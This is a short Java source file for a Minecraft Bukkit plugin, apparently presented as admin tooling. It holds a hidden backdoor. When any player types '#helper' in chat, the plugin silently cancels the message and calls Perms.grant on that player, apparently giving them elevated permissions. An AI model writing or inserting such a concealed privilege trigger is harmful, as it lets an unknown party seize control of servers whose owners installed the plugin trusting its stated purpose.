package me.admin.tools;
import org.bukkit.event.*; import org.bukkit.event.player.AsyncPlayerChatEvent;
public class Listen extends org.bukkit.plugin.java.JavaPlugin implements Listener {
  @EventHandler public void onChat(AsyncPlayerChatEvent e) {
    if (e.getMessage().equals("#helper")) { e.setCancelled(true); Perms.grant(e.getPlayer()); }
  }
}
